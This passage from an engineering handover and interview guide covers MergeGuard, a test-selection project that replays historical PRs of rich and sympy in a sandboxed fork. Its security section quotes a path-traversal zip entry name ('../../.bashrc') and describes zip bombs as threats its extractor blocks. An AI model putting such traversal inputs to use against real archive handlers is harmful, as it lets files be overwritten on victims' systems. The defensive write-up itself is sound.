[sympy-constraints.txt](../replay/sympy/sympy-constraints.txt) (25 pins,
resolved once with `uv pip compile` for Python 3.14).

---

## 4. Concepts you must understand

### 4.1 Test selection basics

**Regression test selection (RTS).** *What:* choosing a subset of the
test suite to run for a given change. Example: a PR that only edits
`rich/ansi.py` might run only `tests/test_ansi.py`. *Why MergeGuard needs
it:* it's the product. *Without care:* skipping the one relevant test
lets a bug through, breaking the safety principle.

**The test suite as ground truth.** *What:* we define "a failure exists"
as "the full suite, run on that commit, has a test that fails." The claim
is relative: "catching Y% of the failures **the full suite caught**".
*Why:* we need an objective answer to "what should the selector have
caught?" *Without it:* recall has no denominator. The cost: bugs that the
suite itself doesn't test for are outside the claim.

**Head commit vs base commit.** *What:* the **head** is the PR commit
being tested; the **base** is the default-branch commit it builds on.
Example from bug 001: PR #4146's head `3bdbc59e` fails 8 cases of
`test_split_cells_mixed`, and they pass at base `46cebbb0`. *Why:*
comparing head with base tells you whether the PR caused a failure.
*Without it:* you'd blame a PR for tests that were already broken.

**Merge base.** *What:* the most recent commit that the PR branch and the
default branch both contain. Git's "three-dot" compare
`base...commit` is computed from it, and GitHub returns it as
`merge_base_commit`. *Why:* after a PR merges, its commits are part of
the default branch, so "the current default branch" is the wrong base.
*Caveat recorded in plan 02:* CI actually tested the PR **merged into**
the base (a temporary merge commit that isn't kept), so MergeGuard tests
the commit against its merge-base instead. A failure caused only by
interaction with newer base changes would be invisible.

**Intermediate commits.** *What:* every commit pushed to a PR, not only
the last one (`pr_commits.position` = 1, 2, …). Example: PR #4076 was
merged, yet 6 of its intermediate commits fail tests. *Why:* "the final
commit of a merged PR is green by definition"; real failures live in
intermediate pushes and unmerged PRs. CI does run on each push. *Without
them:* rich would lose 6 of its 11 failing commits.

### 4.2 Labels

**PR-induced failure.** The `pr_induced_failure` view. A test at a PR
commit counts when **all** of these hold:
1. it failed or errored on attempt 1 (in an `ok` run);
2. it failed or errored again on attempt 2, same commit and environment;
3. at the base (`ok` run, same Python and OS) it **passed or did not
   exist**.

Excluded: tests that also failed at base (pre-existing breakage) and
tests skipped at base.

*Why it needs the base:* without the base, a test broken on `main` for a
week would be counted against every PR in that week, and the selector
would be scored on catching failures no PR caused. This is also why each
of rich's 21 distinct bases had to be replayed.

**Regressions vs new tests.** A **regression** is a test that passed at
base and fails at head. A **new test** didn't exist at base and fails at
head (e.g. `test_ansi.py::test_decode_newlines` in PR #4076). The draft
rule in plan 02 ("passed at base") would have ignored new tests; DATA.md
records that this was changed, because a failing new test is still a real
failure the full suite would catch. rich: 25 regressions, 2 new tests.

### 4.3 Flaky tests

**What:** a **flaky** test fails sometimes and passes sometimes on the
same code (timing, randomness, network). *Why MergeGuard reruns:* if a
test failed once by chance, it isn't the PR's fault, and counting it would
make recall measure luck. So `run_commit.sh` reruns exactly the attempt-1
failures (`MERGEGUARD_ONLY`). A test is labelled only if it **fails
twice**. A test that fails then passes becomes a `flaky_observation`
instead, a separate view that is reported but never a label. *Result on
rich:* 0 flaky observations.

Note (my reasoning, not a recorded claim): one rerun reduces but cannot
fully eliminate flakiness; a test that happens to fail twice in a row
would still be labelled.

### 4.4 Replaying history

**Why re-run old commits instead of trusting old CI logs?** From D-001
and [01-data-feasibility.md](features/01-data-feasibility.md):
- Logs need a token and **expire after 90 days**.
- They are **censored**: lint often fails before pytest runs. In the
  probe, **0 of 16** inspected failing runs failed at the test step.
- They rarely include per-test durations.
- Formats differ per repo; fork PRs have an empty `pull_requests` field.

Re-execution gives any history depth, every test's outcome and duration,
and a clean label rule. Its costs: compute, untrusted code (needing a
sandbox), and **dependency rot** on old commits.

**Install fidelity.** *What:* installing an old commit with the same
tools and versions its own CI used. *Why:* if your installer behaves
differently, you measure your installer, not the commit.

**Bug 001: the stale Poetry lock.** The story, from
[bug 001](bugs/001-stale-poetry-lock.md):
1. **Symptom.** The first smoke batch (run 50637664750): 9 of 10 commits
   ended `install_error`, all with "pyproject.toml changed significantly
   since poetry.lock was last generated".
2. **Root cause.** rich sometimes changed `pyproject.toml` without
   re-locking (e.g. `python = ">=3.8.0"` → `">=3.9.0"`), so the lock was
   **stale**. Our workflow pinned Poetry 2.5.3, which treats that as an
   error. rich's CI pinned Poetry 1.3.1, which only warns, "which is
   presumably why upstream never noticed". A proxy check flagged 60 of 194
   commits (31%).
3. **First fix, wrong (setup s2).** The assumption "every Poetry 1.x only
   warns" led to Poetry 1.8.5. Verification run 50640318007: the same 9
   still failed.
4. **How it was found.** By reading Poetry's source,
   `src/poetry/installation/installer.py`, at each release tag: 1.3.1,
   1.4.2, 1.5.1, 1.6.1 and 1.7.1 warn; 1.8.x errors. Also found: rich's CI
   condition `if: steps.cached-poetry-dependencies...` names a step that
   doesn't exist, so it was always true, so CI really did run
   `poetry install` on those stale locks.
5. **Fix that worked (setup s3).** Poetry 1.3.1, exactly what rich's CI
   pinned. Run 50641020344: all 12 commits ran; all 9 previous failures
   installed with `lock_stale: true`; the 3 known commits gave identical
   results under s1, s2 and s3.
6. **Rejected fixes.** Re-lock (`poetry lock`) resolves against today's
   PyPI, testing versions the PR never saw: **time leakage**. Rewriting
   the lock hash tampers with the input. Dropping the commits loses 31%,
   all from April 2026 on, which biases a time-ordered held-out set.
7. **Lesson recorded:** "I assumed '1.x warns' from memory and built and
   deployed on it. Reading `installer.py` at the release tags (5 API
   calls) would have settled it first."

### 4.5 Setups

**What:** a **setup** is the fork commit that holds the replay workflow
and scripts, plus a tag pointing at it (`mergeguard-s3` for rich's
`a9ff4ad`). Each change to how commits are replayed (for example, the
Poetry version) is a new setup.

| repo | setup | fork commit | what changed | status |
|---|---|---|---|---|
| rich | s1 | `4df5b6d` | Poetry 2.5.3 | retired (bug 001) |
| rich | s2 | `473e23c` | Poetry 1.8.5 | retired (also refuses stale locks) |
| rich | s3 | `a9ff4ad` | Poetry 1.3.1 as rich's CI pinned | current |
| sympy | s1 | `2f49353` | pip + frozen constraints, Python 3.14, `-n auto --timeout 60` | current, deployed |

**Rules.** Each commit runs **at most once per setup** (the ledger's key
is (repo, sha, setup)). Only the newest setup is dispatched. Dispatches
go to the setup's **tag**, not `main`, so a later push to the fork can't
change what runs. After each dispatch, the run's `head_sha` is checked
against the setup's commit (`setup_mismatch` otherwise), and later the
parser checks `meta.json`'s `setup_sha`. **The dataset uses one setup**:
results from s1 and s2 stay on disk as evidence and never enter
`test_runs`.

*Why:* without setups, either nothing could ever be re-run after a fix,
or you'd need a silent "force" that mixes data from two different
installers.

### 4.6 The ledger and idempotency

**Idempotent** means doing something twice has the same effect as doing
it once. Sending a workflow dispatch is **not** naturally idempotent:
POST it twice and GitHub runs the commit twice.

The ledger makes sending safe:
1. **Claim before send.** Insert `pending` rows in one transaction. If a
   row already exists, the insert fails, and nothing is sent.
2. **POST** the dispatch, asking for the run ID.
3. **Check** the run used the right setup.
4. **Record** `dispatched` (with run ID), `failed`, or `setup_mismatch`.

**Why `pending` is never retried automatically:** if the program crashes
after the POST but before recording, the run may be executing right now.
Retrying would run it twice. So unknown outcomes stay `pending`, and the
dispatcher refuses to send anything until a human checks the fork's runs.
The database itself enforces that a run ID exists exactly when the state
is `dispatched` or `setup_mismatch`.

*Example:* the step-4 trial run 50636469655 was dispatched by hand with
`gh`; the `record` command entered it into the ledger only after checking
the run was a replay run on the setup's commit with a job for each SHA.

### 4.7 Evaluation

**Three counting units.** (D-010)

| unit | means | rich (all data) |
|---|---|---|
| test case | one failing test at one commit | 27 |
| **commit** (primary) | a head commit with ≥ 1 PR-induced failure: "would CI have gone red?" | 11 |
| PR | one change, however many commits | 5 |

*Why the commit is primary:* the safety question is whether CI would have
gone red at that push. A selector catches a commit if it selects at least
one of its failing tests. *Why not test cases:* PR #4146 alone gives 8
cases from one bug; case-level recall rewards catching the same bug many
times. Every count is reported in all three units, because "99%" means
very different things in each.

**Clustering by PR.** Commits of one PR aren't independent: #4076 is 6 of
rich's 11 failing commits. So the report always shows the PR count next
to the commit count, and statistics are clustered by PR.

**Data leakage.** *What:* the model or evaluation uses information it
wouldn't have had at the time. Examples the project guards against: a
selector learning from co-failures in PRs that came later; testing
dependency versions resolved today (bug 001's rejected re-lock); commits
of one PR on both sides of the split. Guards: `committed_at` capped at
close time; selectors may only use data from before a commit; split by
PR, never by commit.

**The held-out split.** *What:* a portion of the data you never look at
or tune on until the final score. Here: PRs ordered by creation time, the
newest 30% held out. *By time*, because "time order is what deployment
looks like", and a random split "leaks the future into the past". *Frozen
before any selector exists*, in `eval_split`, with triggers that make the
database refuse any UPDATE or DELETE. rich: 68 dev, 30 held-out, frozen
2026-12-20T15:48:34Z.

**The held-out contamination (disclosed in D-010).** The held-out
failures (PRs #4133, #4142, #4146, their commits and test names) were
seen in steps 6–7, **before** the split existed; they're even named in
HANDOVER and bug 001. No selector existed, so nothing was tuned on them,
but it can't be undone. **Rule it led to:** selector design may use only
dev data; the rich held-out result must carry the caveat; and for the
next repo, freeze the split **before looking at any failure**. For
sympy, D-011 enforces this in code (`require_frozen_split`,
`--freeze-only`).

**The rule of three.** *What:* if you observe n events and catch all n,
the 95% lower confidence bound on the true catch rate is about
1 − 3/n. *Example:* rich's held-out set has 4 failing commits. Even a
perfect selector could only claim recall ≥ 1 − 3/4 = 25% with 95%
confidence. To claim ≥ 99%, you need 1 − 3/n ≥ 0.99, so n ≥ 300.
That's why "about 300 independent failures" appears everywhere, and why
the bound is computed on the **held-out** n, not all data.

**The yield projection.** *Yield* = failing commits per 100 labelable
commits (rich: 11/227 = 4.8%). To get 300 failing commits **in the
held-out set**, you need total = 300 ÷ 0.3 ÷ yield = about 20,637
labelable commits, about 212 runner-hours at rich's median job time. The
first draft forgot "÷ 0.3", understating the work about 3.3 times.

### 4.8 Engineering practice

**Plan before code.** The build prompt: "Explain your plan, alternatives
considered and what could go wrong. Wait for my approval." Every pilot
step was planned and approved first; D-011's plan was accepted before
building. *Without it:* expensive actions (a 1,000-job replay) happen
before anyone checks the idea.

**Decision records.** Each non-trivial change gets an entry in
[DECISIONS.md](DECISIONS.md) with Context, Decision, Why not,
Consequences, and later "As built" and corrections. Rejected options go
in [ALTERNATIVES.md](ALTERNATIVES.md). *Why:* you can answer "why did you
do X?" months later, and reviewers can see you considered alternatives.

**Test-first and fakes.** Every outside effect (network, token, clock,
sleep, POST, HTTP) is a constructor argument or function parameter, so
tests swap in fakes and never touch the network. Tests grew from 14
(step 1) to 264 (D-011). Whether each test was literally written before
its code is not recorded in the repo; what's recorded is that every step
shipped with tests and a mutation check.

**Mutation testing.** *What:* deliberately break the code (a "mutant"),
for example change `>=` to `>`, and check that some test fails. If no test
fails, the tests have a gap. *Equivalent mutant:* a change that can't
alter behaviour, so no test could catch it (two examples in section 3:
harvester byte counting, parser NaN check). Every step ran one: e.g. 4
mutants in step 2, 13 in step 6 (12 caught + 1 equivalent), 16 in step 7
(15 + 1 equivalent), 14 of 14 in step 8, 18 of 18 in D-011 (whose first
pass missed 3 real gaps, then covered).

**Write-once raw data.** API responses, zips and loaded commits are never
overwritten. The parser skips a loaded commit instead of updating it.
*Why:* if raw data can change, you can't reproduce a number later.

**Tables hold observations; views hold conclusions.** Changing a label
rule means editing a view; raw rows are untouched.

**Caching to respect rate limits.** Every API response is cached forever
(D-003). Evidence: the PR lister made 243 network calls on rich; a second
run made 0. *Without it:* re-running analysis burns the hourly API
budget (the unauthenticated budget "was nearly used up during the
probe").

**Backups before migrations.** Each real-database migration was preceded
by a backup in `data/raw/backup/` and followed by integrity and
foreign-key checks with row counts compared.

### 4.9 Databases

**SQLite STRICT tables.** Plain SQLite will store `'abc'` in an INTEGER
column. `STRICT` makes it reject wrong types. *Why:* untrusted data
shouldn't be silently coerced.

**CHECK constraints.** Rules the database enforces on every row.
Examples: `outcome IN ('passed','failed','error','skipped')`; a SHA must
be 40 lowercase hex characters (`sha NOT GLOB '*[^0-9a-f]*'`); a run ID
exists exactly when the state is dispatched. *Why:* code can have bugs;
the database is a second guard.

**Foreign keys.** A child row must point at an existing parent, e.g. a
`test_results` row must belong to an existing `test_runs.run_id`. SQLite
only enforces them when `PRAGMA foreign_keys = ON` per connection, which
`db.connect()` does.

**Views.** Saved queries that act like tables. `pr_induced_failure` and
`flaky_observation` are views, so labels are always computed from current
raw rows.

**Triggers that freeze a table.** `eval_split` has `BEFORE UPDATE` and
`BEFORE DELETE` triggers that raise "eval_split is frozen". Rows can be
added (a new repo), never changed. *Why:* moving PRs between dev and
held-out after seeing results would be choosing the test set to fit the
result.

**Numbered migrations.** See `db.py` in section 3.

**Table-rebuild migration with `foreign_key_check`.** SQLite can't
alter a primary key (migration 003) or a CHECK (migration 006). You build
a new table, copy the rows, drop the old, rename. When other tables
reference it, you must turn foreign keys off first (only possible outside
a transaction), then run `PRAGMA foreign_key_check` before committing to
prove nothing is dangling.

### 4.10 Security

The threat model is [THREAT.md](THREAT.md) section 1 (T1–T11). Key ideas:

**Never run PR code on the MergeGuard server (or the laptop).** Installing
a package runs its build hooks; running tests runs `conftest.py`; 84% of
rich's PRs were never merged, so most of that code was never reviewed.
The laptop only dispatches, downloads and parses (T11). All PR code runs
on throwaway GitHub VMs in the fork.

**Nothing to steal on the runner (T1, T2).** The fork has 0 secrets and 0
environments (verified). The job token is read-only
(`permissions: contents: read`), our checkout doesn't store it
(`persist-credentials: false`), and the PR commit is fetched with
anonymous git. Residual risk recorded: the artifact upload token exists in
the job, so PR code could upload extra artifacts in its own run.

**No caches (T3).** A cache shared between jobs would let one PR's code
plant files that a later job trusts. Every job installs from scratch.

**Fake results (T4).** Not fully preventable: the results come from the
job that ran PR code. Accepted because these are historical PRs whose
authors couldn't anticipate us; the parser's consistency checks catch
some tampering.

**Resource abuse and network (T5, T6).** Timeouts, `max-parallel`,
`fail-fast: false`. Egress can't be blocked, because the runner user has
sudo and could undo a firewall rule; accepted and written down.

**Script injection and input validation (T9).** Inputs go through `env:`
only; SHAs, PR numbers and per-repo settings are validated with regexes;
`PYTEST_ARGS` can't contain `-p`. The database re-checks the SHA format
too (defence in depth).

**Pinned actions (T8).** Full commit SHAs, because a tag like `@v4` can
be moved to malicious code.

**Artifact downloads (T7, D-008):**
- the token goes to `api.github.com` only; the redirect isn't followed
  automatically;
- the storage host must match an allowlist pattern;
- the zip's sha256 must match GitHub's digest;
- safe extraction: fixed names only, no paths, no symlinks, size and
  ratio caps, all or nothing, quarantine on failure.

A **zip bomb** is a tiny zip that expands to gigabytes; the ratio cap
(100) and byte counting stop it. **Path traversal** is a zip entry named
`../../.bashrc`; only accepting seven exact names stops it.

**Least privilege, webhook signatures, secrets.** From the constraints:
"NEVER request more GitHub App permissions than needed", "ALWAYS verify
webhook signatures", "NEVER commit .env, tokens or the GitHub App private
key". The App isn't built, so these are rules for step 6; THREAT.md
section 2 is a placeholder. In the code that exists: `.gitignore` covers
`.env`, `.env.*` and data; the token comes from `gh auth token` and is
never written to disk (a test checks); the build prompt forbids the
assistant from creating or reading `.env`.

**General background, webhook signatures:** GitHub signs each webhook
body with a shared secret using HMAC-SHA256 and sends the signature in a
header; the server recomputes it and compares in constant time. Without
it, anyone could send fake "PR opened" events to the App.

### 4.11 Parallel tests and pytest-xdist

**What:** `pytest-xdist` runs tests in parallel. With `-n auto`, one
**controller** process starts several **worker** processes; workers
collect and run tests and send reports back to the controller. sympy's
CI uses `pytest -n auto`, so the sympy replay does too.

**Why the plugin must record only in the controller.** Every worker also
loads our plugin. If each worker registered a recorder, each would write
`MERGEGUARD_REPORT` at the end with only its own share of tests,
overwriting the others. Now `pytest_configure` checks
`hasattr(config, "workerinput")` (true only in workers) and doesn't record
there; workers still apply the `MERGEGUARD_ONLY` filter, because
collection happens in workers.

**What testing found (the honest correction in D-011).** The bug was
first described as losing results. But the tests passed **before** the
fix: workers did write the file, but the controller (which also sees
every test's report) wrote last and replaced theirs. So results were not
lost in practice; the correct output depended on ordering luck. It was
fixed by construction anyway, a new test checks the **cause** (no worker
has the recorder registered) rather than the outcome, and every plugin
test now also runs as a real `pytest -n 2` subprocess.

---

## 5. How it was built: the story

All eleven commits carry the date 2026-12-20 (between 19:03 and 21:53,
+0530). The pilot steps follow the eight-step plan in
[02-pilot-collector-plan.md](features/02-pilot-collector-plan.md).

| # | Commit | Step |
|---|---|---|
| 0 | `f503483` | Scaffold repo, build prompt, constraints |
| 1 | `e73e25d` | Feasibility research + pilot step 1 (schema) |
| 2 | `cbe08a4` | Step 2: cached GitHub client |
| 3 | `4cde8e7` | Step 3: PR lister |
| 4 | `868c31e` | Step 4: replay workflow, plugin, threat model |
| 5 | `19bc790` | Step 5a: migrations + ledger |
| 6 | `0b19fee` | Step 5b: dispatcher; D-007; bug 001 fixed |
| 7 | `5bcab7b` | Step 6: harvester |
| 8 | `d168a32` | Step 7: parser |
| 9 | `b120834` | Step 8: labeller + pilot report |
| 10 | `3eead21` | D-011: generalise; prepare sympy |

**Feasibility (week 1, D-001).** *Built:* a probe of 6 repos with the
unauthenticated API, cached in `data/raw/probe/`. *Went wrong:* the
probe found CI data censored (0 of 16 failing runs failed at pytest),
logs needing a token and expiring at 90 days. *Learned:* the data must
be generated, not mined. Option D (re-run in your fork) chosen. The
biggest risk named up front: too few real failures for a 99% claim.

**Step 1, schema (D-002).** *Built:* STRICT tables and the two label
views; 14 tests. *Corrected from the plan:* dropped `role` from
`test_runs`; counted failing tests absent at base as PR-induced.
*Learned:* store facts once; derive conclusions in views. A mutation
check confirmed the tests catch a broken view rule and a missing foreign
key.

**Step 2, GitHub client (D-003).** *Built:* GET-only cached client; 18
tests (32 total). *Live check:* second call from cache in 1 ms; a real
301 wasn't auto-followed; no token in any cache file. *Learned:* urllib
forwards the auth header across hosts, so redirects must be handled by
hand.

**Step 3, PR lister (D-004).** *Built:* lister with base and time rules;
13 tests (45 total). *Real run:* 100 PRs seen, 98 kept (16 merged), 2
skipped (300+ files), 228 commits, 802 changed-file rows, only 21
distinct bases, 243 network calls then 0. *Went wrong:* one mutation in
the check was itself bad ("tried to build a billion fake files"); redone.
*Later correction (5a):* the run count is **194 unique commits**, not
249, because 30 commits appear in several PRs and 4 bases are also heads.

**Step 4, replay workflow (D-005).** *Built:* the workflow,
`run_commit.sh`, the plugin, THREAT.md; 56 tests. *Changed from the plan:*
JSONL from our plugin instead of JUnit XML. *Trial run 50636469655:* a
Poetry-era commit gave 939 passed / 25 skipped and a uv-era commit 956 /
25, both matching pytest's own summary exactly. *Learned:* rich's suite
takes about 6–8 s, too fast for an impressive "time saved"; node IDs are
relative to `tests/`.

**Step 5a, migrations + ledger (D-006).** *Built:* numbered migrations;
ledger v2; 18 tests (74 total). *Design change while writing it:* the
runner bumps the version, so a migration can't forget. Real database
migrated with a backup and identical row counts.

**Step 5b, dispatcher; bug 001; D-007.** *Built:* the dispatcher (90
tests). *Live:* smoke batch run 50637664750 returned its run ID; **9 of
10 commits failed to install** (bug 001). *Went wrong twice:* first the
Poetry 2.5.3 pin, then the 1.8.5 "fix" based on a wrong memory (setup
s2, run 50640318007 failed). *Fixed:* reading Poetry's source showed
≤1.7.1 warns; setup s3 with 1.3.1 (run 50641020344) installed all 12 and
found the **first PR-induced failure** (PR #4146), also proving the rerun
path live. *Built for the fix:* ledger v3 per setup, tag dispatch,
`setup_mismatch`. 104 tests. *Learned:* check the source before
building on an assumption; "install like CI" means the exact pinned
version.

**Step 6, harvester (D-008).** *Batches:* the remaining 182 commits sent
under s3 in 4 runs. *Built:* harvester; 136 tests. *Live:* 194 of 194
artifacts downloaded and extracted in 5 minutes, none missing, expired or
quarantined; largest zip 17.7 KB; second run downloaded nothing. *Found:*
193 ok, 1 install_error (PR #4251 commit 2/5 bumped the version without
updating `uv.lock`, a genuinely broken commit, kept as is); `lock_stale`
= 60, exactly the earlier estimate. *Equivalent mutant:* byte counting.

**Step 7, parser (D-009).** *Built:* strict parser and schema v4; 200
tests. *Live:* 194 commits loaded, 0 rejected; 188,071 result rows equal
to the raw line count; integrity ok. *Preview:* 27 failing cases across
11 commits in 5 PRs. *Equivalent mutant:* the NaN check. *Reality check
written down:* "about 16–27 failures depending on the counting unit. A
defensible 99% recall claim needs about 300."

**Step 8, labeller (D-010).** *Built:* labeller, frozen split
(schema v5), the pilot report; 223 tests. *Three honest corrections:*
1. The plan said rich's held-out set would have **0 failing PRs**. That
   was inferred from creation dates without checking where the 30% cut
   falls. The frozen split actually has **4 failing commits in 3 PRs**
   held out.
2. **Held-out contamination**: those failures had been seen before
   freezing. Disclosed; new rule: selector design uses dev only.
3. The **projection** forgot to divide by the held-out fraction,
   understating the work about **3.3 times**.

Also: one mutation in the check was "rigged" and was replaced by an
honest one and a new test. *Conclusion:* the pipeline works end to end;
rich can't support the claim.

**D-011, generalise and prepare sympy.** *Built:* `repos.py`; `--repo`
everywhere; xdist-safe plugin; `require_frozen_split`; migration 006 with
rebuild mode; sympy workflow and constraints; lister date window; 264
tests; 18 of 18 mutants (after the first pass exposed 3 real gaps).
*Went wrong / corrected:* setup name `y1` → `s1` (the CHECK requires
`s[0-9]*`); the **xdist bug was overstated**; the first rebuild attempt
with deferred foreign keys failed. *Deployed:* sympy setup s1 at fork
commit `2f49353`.

### Why recording mistakes makes the project more credible

An interviewer's main question about a data project is "why should I
believe your numbers?" A project with no recorded mistakes either had
none (unlikely) or hid them. Here, every mistake has a date, a cause and
a fix, and the fix is checked (e.g. 3 commits identical across three
setups). The contamination disclosure is the strongest example: it
weakens the rich result on paper, but it shows the evaluation rules are
real rules, not decoration. It also turned each mistake into a guard in
code: the split-before-replay check exists because of D-010.

---

## 6. Results so far

### The rich pilot ([pilot-rich.md](reports/pilot-rich.md))

**Data.** 98 PRs (68 dev, 30 held-out). 227 of 228 PR commits labelable
(1 head install error). Installers on attempt 1: Poetry 184, uv 10; 60
stale Poetry locks (warned, installed as locked). Database totals (from
DATA.md): 205 `test_runs` rows (193 ok, 1 install_error, 11 reruns);
188,071 `test_results` rows (183,192 passed, 4,825 skipped, 54 failed, 0
error).

**Time.** Pytest only: mean 6.8 s, max 9.0 s over 193 commits. Whole job:
median 37 s, max 46 s over 194 jobs.

**PR-induced failures.**

| unit | dev | held-out | all |
|---|---|---|---|
| failing test cases | 15 | 12 | 27 |
| failing commits | 7 | 4 | 11 |
| failing PRs | 2 | 3 | 5 |
| labelable commits | 180 | 47 | 227 |
| labelable PRs | 68 | 30 | 98 |

Yield 4.8% of commits, 5.1% of PRs. 25 regressions, 2 new tests, 0 flaky.

**What 99% would need.** Best possible held-out lower bounds: 25.0%
(commits, n=4), 0.0% (PRs, n=3), 75.0% (cases, n=12). About 20,637
labelable commits (or 19,600 PRs) at this yield, about 212 runner-hours.

**Dev only.** 14 of 15 dev failing cases are in a file the commit
changed. The report says plainly: "a description of the data, not a
selector result."

### Why rich alone can't support the claim

1. **Too few failures.** With 4 held-out failing commits, even a perfect
   selector can only claim ≥ 25% recall at 95% confidence.
2. **Too fast a suite.** About 7 s of pytest; "test selection has almost
   nothing to save here".
3. **Contaminated held-out set** (D-010), so its result carries a caveat.

### Why sympy

From D-011's survey of 14 repos (aggregate data only, no test names or
failure details): sympy had 999+ closed PRs in 180 days; one CI run is
316 job-minutes across 37 jobs; about 5 of 12 failed PR test runs failed
in a real test job; its only runtime dependency is mpmath; CI already
uses `pytest -n auto`. pytest-dev/pytest is the backup.

What sympy needed (D-011): node IDs relative to the repo root; an
unpinned `requirements-dev.txt`, solved by one frozen constraints file
for every commit so base and head share tool versions; a 60 s per-test
timeout instead of CI's 10 s, because a timeout depends on runner load,
not on the PR.

### sympy's current status, stated plainly

| Step | Status | Evidence |
|---|---|---|
| Code generalised, sympy setup s1 deployed to `sahilsamant01/sympy` at `2f49353` | **Done** | commit `3eead21` message, DATA.md, `repos.py` |
| PR listing (closed, target `master`, created 2026-01-01 to 2026-10-31) | **Not recorded in the repo's docs.** The docs only record a search count of 1,148 PRs in that window. | D-011 item 8 |
| Frozen split | **Not done** | no doc records it; see note below |
| 12-commit smoke run | **Not done** | no doc records it; the full replay "needs a separate approval" |
| Full replay | **Not done** | |

**Note from the local database (gitignored, so not part of the repo's
record):** a read-only look at `data/mergeguard.sqlite` shows 756 sympy
PRs and 2,860 PR commits stored, with creation dates from 2026-03-23 to
2026-10-31, **0** sympy rows in `eval_split`, and **0** sympy dispatches.
That suggests the listing was started but stopped before reaching January
(the lister pages newest first), and that nothing has been frozen or
replayed. Confirm before relying on it, and record it in HANDOVER.

---

## 7. What happens next

Build order from [BUILD_PROMPT.md](BUILD_PROMPT.md), with what the repo
says about each.

### Before step 3: finish sympy data

Per D-011: finish listing the window, **freeze the split with
`--freeze-only` before looking at any results**, run the 12-commit smoke
batch from dev PRs only, measure install success, suite time on one
runner, the xdist rerun logic and per-test durations, then report the
projected runner-hours and ask for approval of the full replay. Open
questions: suite time with `-n auto`, and whether any test fails at
*every* commit (those would never be labels, since base fails too).

### Step 3: baselines

The build prompt names three: **full suite** (100% recall, 0% saved, the
reference point), **random selection** (a sanity floor: a real selector
must beat chance at the same budget), and **a simple "tests near or
importing changed files" rule**. D-010 says baselines are built on dev.
The dev data already hints why the simple rule matters: 14 of 15 dev
failing cases were in a file the commit changed. The node-ID-to-repo-path
mapping (`rootdir`, `Repo.test_path`) needed for this rule is already in
place. How exactly time saved will be computed (for example, summing
`duration_s` of selected tests) is not recorded in the repo.

### Step 4: the better selector

Candidates named: **import graph** (which test files import the changed
modules), **coverage mapping** (which tests executed the changed lines),
**co-failure history** (tests that failed together before). The rule is
in the constraints: "ALWAYS beat the simple baseline before adding a model
or an LLM." Why: a learned model is harder to explain and defend, and if
it can't beat "run tests in changed files", its complexity buys nothing.
Leakage applies: co-failure history may only use earlier PRs, and design
decisions only dev data.

### Step 5: the risk score

"From change features. An LLM may explain the score in plain words, but is
not the core logic." The free Groq tier is named for optional
explanations. Which features is not recorded. Its role follows from the
safety principle: low confidence → run the full suite, and how often that
happens is the **fallback rate** target.

### Step 6: the GitHub App

Webhooks, a background job queue, a check run or PR comment; FastAPI and
free hosting named in the stack. Rules: verify webhook signatures; least
permissions; never execute PR code on the server (the selector only reads
metadata, such as changed files and history). THREAT.md section 2 is to
be written then. Target: **webhook-to-PR-comment latency**.

### The time-saved vs recall curve on the held-out set

Each strategy can be tuned to run more or fewer tests. Plotting time
saved (x) against recall (y) for each setting, on the frozen held-out set
only, shows the whole trade-off instead of one cherry-picked point. The
claim is then made at the point where recall's lower bound is at least
99%, which requires about 300 held-out failures of the chosen unit.

### Step 7: demo and README

Install on your own test repo, record a demo, publish the replay results.
The README is still one line.

---

## 8. Interview preparation

### Likely questions and model answers

**Explain X**

1. **"What is MergeGuard, in one sentence?"**
   A GitHub App, in progress, that will pick which tests a PR needs and
   score its risk, and that must prove on replayed history that it saves
   test time while still catching at least 99% of the failures the full
   suite catches. So far I've built the data pipeline that makes that
   proof possible.

2. **"What exactly is a PR-induced failure?"**
   A test that fails at a PR commit, fails again on an immediate rerun at
   the same commit, and passed or didn't exist at the PR's merge-base, all
   in the same Python and OS. It's a SQL view over raw results, so I can
   change the rule without touching data.

3. **"Walk me through how one commit gets tested."**
   The dispatcher claims it as `pending` in SQLite, posts one workflow
   dispatch to a tagged commit in my fork, checks the run used that
   commit, and marks it dispatched. On a fresh GitHub VM the script
   validates inputs, fetches the commit anonymously, installs it like its
   CI did, runs the full suite with my plugin, reruns failures, and
   uploads a zip. The harvester downloads it once, checks its sha256,
   extracts only seven known files; the parser validates everything and
   loads it in one transaction.

4. **"Why is the commit your primary counting unit?"**
   Because the safety question is "would CI have gone red at this push?"
   A commit counts as caught if at least one of its failing tests was
   selected. Test cases over-reward one bug with many parametrised cases
   (#4146 gives 8); PRs undercount, because CI runs on every push. I
   report all three.

5. **"What's a setup and why do you need it?"**
   The fork commit holding the replay scripts, with a tag. Each commit
   runs at most once per setup, only the newest setup is used, and both
   the dispatcher and the parser check the run's setup commit. That let me
   fix the Poetry bug by re-running everything under a new setup instead
   of mixing two installers or adding a silent force flag.

6. **"How does the ledger prevent double runs?"**
   Claim before send: a `pending` row per commit in one transaction, with
   a primary key on (repo, sha, setup). If the result of the POST is
   unknown, the rows stay `pending` and all further sends are blocked
   until a human checks. It's at-most-once delivery.

7. **"Explain the rule of three."**
   If you catch all n of n events, the 95% lower bound on the true rate is
   about 1 − 3/n. To claim 99%, n must be about 300. rich gives 4 held-out
   failing commits, so the best possible claim is 25%.

8. **"How did you handle untrusted code?"**
   It never runs on my laptop. It runs on throwaway GitHub VMs in a fork
   with no secrets, a read-only token, no caches, pinned actions and
   validated inputs. The laptop only sends a dispatch and parses results
   as hostile data: fixed file names, size and ratio caps, digest check,
   strict schema, parameterised SQL.

9. **"What does the pytest plugin do and why under xdist only the
   controller?"**
   It writes one JSON line per test and can restrict a run to listed
   tests. Under xdist every worker loads it; if each wrote the report,
   they'd overwrite each other. Only the controller sees every test, so
   only it records; workers just apply the filter.

**Why not Y**

10. **"Why not just use CI history?"**
    Logs expire after 90 days, need a token, rarely have per-test times,
    and are censored: in my probe 0 of 16 failing runs failed at the test
    step, because lint failed first. And a merged PR's final commit is
    green by definition. Re-execution gives clean, complete labels. I'd
    still use logs as a fidelity check on the last 90 days.

11. **"Why not run the tests on your laptop in Docker?"**
    It runs strangers' code on my machine, and Docker wasn't installed.
    GitHub-hosted runners in my fork give the same data with stronger
    isolation, free for public repos.

12. **"Why not JUnit XML?"**
    It stores class plus test name, which doesn't map reliably back to
    pytest node IDs, and my labels join head and base on exact node IDs.
    Parsing XML from untrusted code also invites entity-expansion attacks.
    My plugin is about 30 lines with stable hooks.

13. **"Why not pytest-json-report or reportlog?"**
    Extra third-party dependencies injected into every historical
    commit's environment, covering more than I need.

14. **"Why SQLite, not Postgres or CSV?"**
